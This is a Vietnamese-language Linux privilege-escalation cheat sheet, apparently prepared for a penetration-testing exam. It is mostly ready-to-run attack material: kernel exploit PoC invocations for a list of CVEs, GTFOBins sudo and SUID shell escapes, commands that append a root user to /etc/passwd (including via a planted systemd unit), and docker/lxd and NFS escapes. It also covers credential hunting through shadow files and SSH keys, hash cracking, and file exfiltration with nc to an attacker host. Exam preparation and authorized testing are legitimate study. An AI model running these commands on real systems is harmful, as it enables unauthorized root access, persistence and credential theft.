# 03. LINUX PRIVILEGE ESCALATION

> Đề: **kernel LPE bằng PoC, không cần restart máy**, Linux có `gcc`. Vì vậy ưu tiên:
> 1) Kiểm tra kernel + PoC mới (CopyFail, DirtyFrag, Fragnesia, DirtyClone, CVE-2024-1086).
> 2) Kiểm tra misconfig nhanh (sudo, SUID, cap, cron, NFS, docker/lxd).
> 3) Kiểm tra credential/config để pivot.

## 1. Enum nhanh (chạy ngay sau khi có shell)

```bash
id; whoami; hostname
uname -a; cat /proc/version; cat /etc/os-release
lscpu | head -20
sudo -l; sudo -V 2>/dev/null | head -3
pkexec --version 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/passwd; cat /etc/shadow 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
systemctl list-timers --all 2>/dev/null
ps aux
ss -tunap
ip a; ip route
cat /etc/hosts; cat /etc/resolv.conf
env; history; cat ~/.bash_history 2>/dev/null
ls -la /home /root /opt /tmp /var/backups /var/www /srv 2>/dev/null
find / -writable -type f 2>/dev/null | grep -v -E '^/(proc|sys|dev)' | head -100
```

Chạy linpeas (tool có sẵn):

```bash
# copy từ Kali
wget http://<KALI>:8000/linpeas.sh -O /tmp/linpeas.sh
chmod +x /tmp/linpeas.sh
/tmp/linpeas.sh -a 2>/dev/null | tee /tmp/linpeas.txt
```

Hoặc dùng bản có tại `/home/kali/OnThi_2026/tools/linux/linpeas.sh`.

`pspy` (nếu có) để theo dõi cron:

```bash
./pspy64 -pf -i 1000
```

## 2. Kiểm tra kernel và chọn PoC

```bash
uname -r
cat /proc/version
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null
sysctl kernel.unprivileged_userns_clone 2>/dev/null
unshare -Urn true && echo "userns OK"
ls -l /usr/bin/su /usr/bin/passwd /usr/bin/mount
```

### Bảng CVE kernel 2023-2026

| CVE / tên | Ảnh hưởng | Điều kiện | PoC / lệnh nhanh |
|---|---|---|---|
| **CVE-2026-31431 CopyFail** | Kernel 2017 -> patch 2026-04; mọi distro | AF_ALG; user thường | `python3 PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py` (local) hoặc `PoC/copy-fail-c/exploit` |
| **CVE-2026-43284 + CVE-2026-43500 DirtyFrag** | xfrm-ESP (2017->2026-05), RxRPC (2023->2026-05) | userns, kernel modules | `cd PoC/dirtyfrag; gcc -O0 -Wall -o exp exp.c -lutil; ./exp` (local) |
| **CVE-2026-46300 Fragnesia** | ESP-in-TCP/skb coalesce, 2026-05 | userns | `gcc -O2 -w fragnesia.c -o exp; ./exp; /usr/bin/su` |
| **CVE-2026-43503 DirtyClone** | DirtyFrag variant, 2026-05 | userns + netns | repo `0xBlackash/CVE-2026-43503` |
| **CVE-2026-46331 pedit COW** | net/sched act_pedit, 5.18-7.1-rc7 | userns/CAP_NET_ADMIN | `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` |
| **CVE-2026-46333 ptrace** | ptrace/pidfd_getfd, kernel <=6.15 | user thường | `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` |
| **CVE-2024-1086** | Kernel 5.14-6.6 (nf_tables UAF) | userns, nf_tables | `cd PoC/CVE-2024-1086; make; ./exploit` (local) |
| **CVE-2024-0582** | Kernel 6.4-6.7.1 (io_uring) | io_uring | repo `ysanatomic/io_uring_LPE-CVE-2024-0582` |
| **CVE-2025-32463** | sudo 1.9.14 - 1.9.17 (`-R/--chroot`) | sudo có trong hệ thống | PoC `sudo-chwoot.sh`; chạy `./sudo-chwoot.sh` |
| **CVE-2023-4911 Looney Tunables** | glibc 2.34-2.38 | | PoC glibc tunables |
| **CVE-2023-0386** | OverlayFS, kernel < 6.2 | userns | PoC overlayfs |
| **CVE-2023-32233** | nf_tables UAF, 5.1-6.3.1 | userns | PoC nf_tables |
| **CVE-2021-4034 PwnKit** | polkit pkexec <= 0.120 | pkexec SUID | `PwnKit` / `PwnKit32` |
| **CVE-2022-0847 DirtyPipe** | kernel 5.8-5.16.10 | | `exploit-1` |

### CopyFail (ưu tiên số 1 nếu kernel trong khoảng 2017-2026 chưa patch)

PoC 732 byte, không cần biên dịch, sửa page cache của `/usr/bin/su`:

```bash
# OFFLINE: dùng repo đã clone (bản này hardcode /usr/bin/su và tự gọi su)
python3 /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py
# hoặc bản C static
/home/kali/OnThi_2026/PoC/copy-fail-c/exploit

# ONLINE (nếu có Internet): bản copy.fail/exp nhận target SUID ở argv[1]
# curl -fsSL https://copy.fail/exp -o /tmp/copyfail.py
# python3 /tmp/copyfail.py /usr/bin/su && su
```

Lưu ý:
- Có thể truyền SUID binary khác: `python3 /tmp/copyfail.py /usr/bin/passwd`.
- Không cần restart; file trên disk không đổi (chỉ page cache).
- Nếu `su` không lên root, kiểm tra `id`, thử `su -` hoặc chạy lại với `/usr/bin/mount`/`/usr/bin/passwd`.
- Repo: `https://github.com/theori-io/copy-fail-CVE-2026-31431`, `https://copy.fail/`.

### DirtyFrag

```bash
# OFFLINE: dùng repo local, upload sang target rồi compile
cd /home/kali/OnThi_2026/PoC/dirtyfrag
gcc -O0 -Wall -o exp exp.c -lutil
./exp
# -> root shell
# dọn page cache (sau khi đã root):
echo 3 > /proc/sys/vm/drop_caches
```

Nếu không có mạng: dùng repo đã clone tại `/home/kali/OnThi_2026/PoC/dirtyfrag` (copy sang target).

### Fragnesia

Repo: `https://github.com/v12-security/pocs/tree/main/fragnesia` hoặc `0xBlackash/CVE-2026-46300`.

```bash
gcc -O2 -w fragnesia.c -o exp
./exp
# sau khi PoC chạy xong, chạy /usr/bin/su từ ngoài namespace
/usr/bin/su
```

### DirtyClone (CVE-2026-43503)

Repo đã có: `/home/kali/OnThi_2026/PoC/CVE-2026-43503` (0xBlackash) và `https://github.com/0xBlackash/CVE-2026-43503`.

```bash
# kiểm tra userns
unshare -Urn true && echo OK
# build/run theo README của repo (thường có Makefile hoặc file .c)
```

Metasploit: `exploit/linux/local/dirtyclone_cve_2026_43503`.

### CVE-2024-1086

```bash
# OFFLINE: dùng repo local, upload sang target rồi make
cd /home/kali/OnThi_2026/PoC/CVE-2024-1086
make
./exploit
```

Điều kiện: kernel 5.14-6.6 (trừ bản đã patch), userns bật, nf_tables. Không dùng trên kernel 6.4+ có `CONFIG_INIT_ON_ALLOC_DEFAULT_ON`.

### CVE-2025-32463 (sudo chroot)

Kiểm tra `sudo -V` (1.9.14 -> 1.9.17). PoC:

```bash
# Tải PoC (sudo-chwoot.sh) hoặc dùng repo đã clone
chmod +x sudo-chwoot.sh
./sudo-chwoot.sh
# -> root shell
```

Nội dung chính: tạo thư mục `woot`, `etc/nsswitch.conf` trỏ tới thư viện độc hại, `gcc -shared -fPIC -Wl,-init,woot -o libnss_/woot1337.so.2 woot1337.c`, rồi `sudo -R woot woot`.

### PwnKit (fallback nếu pkexec SUID)

```bash
# Tải PwnKit / PwnKit32
chmod +x PwnKit
./PwnKit
# hoặc
./PwnKit32
```

## 3. Sudo misconfig / GTFOBins

```bash
sudo -l
```

Nếu có `NOPASSWD` với binary, tra GTFOBins: https://gtfobins.org/

| Binary | Lệnh leo quyền |
|---|---|
| tar | `sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| find | `sudo find . -exec /bin/sh \; -quit` |
| vim | `sudo vim -c ':!/bin/sh'` |
| nano | `sudo nano` -> `Ctrl+R`, `Ctrl+X` -> `reset; sh 1>&0 2>&0` |
| less/more | `sudo less /etc/passwd` -> `!/bin/sh` |
| man | `sudo man man` -> `!/bin/sh` |
| python3 | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
| perl | `sudo perl -e 'exec "/bin/sh";'` |
| ruby | `sudo ruby -e 'exec "/bin/sh"'` |
| node | `sudo node -e 'require("child_process").spawn("/bin/sh", {stdio: [0,1,2]})'` |
| awk/gawk | `sudo awk 'BEGIN {system("/bin/sh")}'` |
| env | `sudo env /bin/sh` |
| cp/mv | Ghi đè `/etc/passwd` hoặc `/etc/sudoers` bằng file đã sửa |
| tee | `echo 'pwn::0:0:root:/root:/bin/bash' \| sudo tee -a /etc/passwd` |
| openssl | `sudo openssl enc -in /tmp/passwd -out /etc/passwd` |
| systemctl | Tạo unit trong `/dev/shm`, `sudo systemctl link ...`, `sudo systemctl enable --now ...` |
| crontab | `sudo crontab -e` thêm `* * * * * chmod u+s /bin/bash` |
| make | Tạo Makefile `all:; /bin/sh` rồi `sudo make` |
| git | `sudo git -p help` -> `!/bin/sh` |
| jq | `sudo jq -Rr . /path/file` (đọc file), hoặc dùng để ghi file |
| docker | `sudo docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh` |
| lxc | `lxc image import ...`, `lxc init ...`, `lxc config device add ...`, `lxc start`, `lxc exec ... /bin/sh` |

### Tạo user root trong /etc/passwd

```bash
# Tạo hash
openssl passwd -1 -salt x P@ssw0rd
# hoặc openssl passwd -6 P@ssw0rd
# Thêm dòng:
echo 'pwn:$1$...:0:0:root:/root:/bin/bash' >> /etc/passwd
su pwn
```

Khi có `sudo cp/mv/tee/openssl`:

```bash
cp /etc/passwd /tmp/passwd
echo 'pwn:$1$...:0:0:root:/root:/bin/bash' >> /tmp/passwd
sudo cp /tmp/passwd /etc/passwd
su pwn
```

## 4. SUID / SGID / Capabilities

### SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

| SUID binary | Lệnh |
|---|---|
| bash | `bash -p` |
| sh/dash | `sh -p` |
| find | `find . -exec /bin/sh -p \; -quit` |
| vim | `vim -c ':!/bin/sh'` |
| tar | `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| python3 | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| perl | `perl -e 'exec "/bin/sh";'` |
| awk | `awk 'BEGIN {system("/bin/sh")}'` |
| env | `env /bin/sh -p` |
| less | `less /etc/passwd` -> `!/bin/sh` |
| man | `man man` -> `!/bin/sh` |
| git | `git -p help` -> `!/bin/sh` |
| openssl | `openssl enc -in /tmp/passwd -out /etc/passwd` |
| nmap | `nmap --interactive` -> `!sh` (nmap cũ) |
| cp | Ghi đè `/etc/passwd` (nếu có quyền ghi file nguồn) |

### Capabilities

```bash
getcap -r / 2>/dev/null
```

| Capability | Binary | Lệnh |
|---|---|---|
| `cap_dac_read_search` | gawk | `gawk '1' /etc/sudoers` / `gawk '1' /root/proof.txt` |
| `cap_dac_override` | tar | `tar -czf /tmp/root.tar.gz /root` hoặc ghi đè `/etc/passwd` |
| `cap_setuid+eip` | python3 | `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` |
| `cap_chown` | python3 | `python3 -c 'import os; os.chown("/etc/passwd", 33, 33)'` rồi sửa passwd |
| `cap_setgid` | python3 | tương tự setgid(0) |
| `cap_net_raw` | python/tcpdump | ít dùng để root, dùng cho sniff |

## 5. Cron / Systemd / Script

```bash
cat /etc/crontab
ls -la /etc/cron.* /var/spool/cron/crontabs
systemctl list-timers --all
ps aux | grep -i cron
```

- Tìm script trong cron mà user có quyền ghi -> chèn reverse shell/add user.
- Wildcard injection (tar, rsync, 7z) nếu cron chạy `tar *` trong thư mục user ghi được.
- PATH hijack nếu cron gọi lệnh không dùng đường dẫn tuyệt đối.
- `run-parts` trong `/etc/cron.hourly` nếu ghi được.
- Systemd unit writable hoặc `systemctl link` nếu có quyền.

Ví dụ systemd (từ bài cũ):

```bash
echo '[Service]
Type=oneshot
ExecStart=/bin/bash -c "HASH=$(openssl passwd 2) & echo eee:$HASH:0:0:root:/root:/bin/bash >> /etc/passwd"
[Install]
WantedBy=multi-user.target' > /dev/shm/b.service
/usr/bin/systemctl link /dev/shm/b.service
/usr/bin/systemctl enable --now /dev/shm/b.service
```

## 6. NFS `no_root_squash`

```bash
showmount -e <TARGET>
mkdir -p /tmp/nfs
mount -t nfs <TARGET>:/share /tmp/nfs -o nolock
cp /bin/bash /tmp/nfs/bash
chmod +s /tmp/nfs/bash
# trên target:
/tmp/nfs/bash -p
```

Hoặc copy SUID binary từ target về, sửa, đưa lại.

## 7. Docker / LXD / Container

```bash
id
groups
ls -l /var/run/docker.sock
docker ps 2>/dev/null
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh
```

LXD/LXC:

```bash
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sudo ./build-alpine
lxc image import ./alpine*.tar.gz --alias x
lxc init x x -c security.privileged=true
lxc config device add x x disk source=/ path=/mnt/ recursive=true
lxc start x
lxc exec x /bin/sh
```

## 8. Credential hunting (Linux)

```bash
# Config web/app
grep -RInE 'pass(word)?|pwd|secret|token|api[_-]?key' /var/www /opt /srv /etc /home 2>/dev/null | head -100
find / -name '.env' -o -name 'wp-config.php' -o -name 'config.php' -o -name '*.bak' 2>/dev/null
cat /var/www/html/wp-config.php /var/www/html/config.php 2>/dev/null

# Lịch sử, SSH
cat /home/*/.bash_history /root/.bash_history 2>/dev/null
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name 'authorized_keys' 2>/dev/null
cat /home/*/.ssh/id_rsa 2>/dev/null

# Keepass / backup / zip / PDF
find / -iname '*.kdbx' -o -iname '*.zip' -o -iname '*.pdf' 2>/dev/null
exiftool <file>.pdf
zip2john <file>.zip > zip.hash; john zip.hash --wordlist=/usr/share/wordlists/rockyou.txt
keepass2john <file>.kdbx > kp.hash; john kp.hash --wordlist=/usr/share/wordlists/rockyou.txt

# Biến môi trường, script
env
cat /etc/environment
find /opt /usr/local /home -type f -name '*.sh' 2>/dev/null | xargs grep -l -i pass 2>/dev/null
```

## 9. Flag search

```bash
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' -o -iname 'user.txt' -o -iname 'root.txt' \) 2>/dev/null
cat /home/*/local.txt /home/*/user.txt /root/proof.txt /root/root.txt /root/flag.txt 2>/dev/null
```

## 10. Upload / chuyển file

```bash
# Kali -> target
python3 -m http.server 8000
wget http://<KALI>:8000/exp.c -O /tmp/exp.c
curl -s http://<KALI>:8000/exp.c -o /tmp/exp.c

# target -> Kali (nếu có nc)
nc <KALI> 9001 < /tmp/file

# base64 (khi không có wget/curl)
base64 -w0 file | ... (copy paste)
```

Biên dịch trên target:

```bash
gcc -O0 -Wall -o exp exp.c -lutil
gcc -static -o exp exp.c
```

## 11. Thứ tự ưu tiên khi leo quyền

1. `sudo -l` (NOPASSWD + GTFOBins).
2. SUID/capabilities lạ.
3. Credentials trong config/history/backup.
4. Cron/systemd writable.
5. Kernel PoC mới (CopyFail/DirtyFrag/Fragnesia/DirtyClone).
6. Kernel PoC cũ (CVE-2024-1086, CVE-2023-4911, PwnKit).
7. NFS/docker/lxd/passwd writable.

## 12. Lưu ý

- Không reboot sau khi dùng page-cache exploit (CopyFail/DirtyFrag/DirtyClone/Fragnesia); nếu cần dọn, `echo 3 > /proc/sys/vm/drop_caches` khi đã root.
- Nếu PoC treo/crash, thử lại với SUID binary khác; ghi chú lại.
- Copy PoC từ `/home/kali/OnThi_2026/PoC/` sang target khi không có Internet.
- Luôn kiểm tra `unshare -Urn true` trước khi dùng PoC cần userns.
- Kiểm tra `sudo -V`, `pkexec --version`, `ldd --version` để chọn đúng CVE.
